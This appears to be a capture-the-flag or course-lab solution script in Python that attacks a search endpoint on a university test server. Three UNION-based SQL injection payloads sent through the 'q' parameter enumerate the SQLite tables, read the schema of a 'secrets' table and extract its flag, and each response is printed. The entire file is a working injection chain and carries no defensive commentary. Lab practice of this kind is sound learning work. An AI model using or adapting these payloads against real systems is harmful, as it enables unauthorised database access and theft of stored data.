import requests

text = "Widget%' UNION SELECT name,type FROM sqlite_master--"

r = requests.get("http://cns-test.idlab.uantwerpen.be:50010/")

print("Status:", r.status_code)
print("Headers:", r.headers)
print("Body:\n", r.text)

r = requests.get(f"http://cns-test.idlab.uantwerpen.be:50010/search?q={text}")

print("Status:", r.status_code)
print("Headers:", r.headers)
print("Body:\n", r.text)

text = "Widget%' UNION SELECT sql,NULL FROM sqlite_master WHERE tbl_name='secrets'--"

r = requests.get(f"http://cns-test.idlab.uantwerpen.be:50010/search?q={text}")

print("Status:", r.status_code)
print("Headers:", r.headers)
print("Body:\n", r.text)

text = "Widget%' UNION SELECT flag,NULL FROM secrets--"

r = requests.get(f"http://cns-test.idlab.uantwerpen.be:50010/search?q={text}")

print("Status:", r.status_code)
print("Headers:", r.headers)
print("Body:\n", r.text)
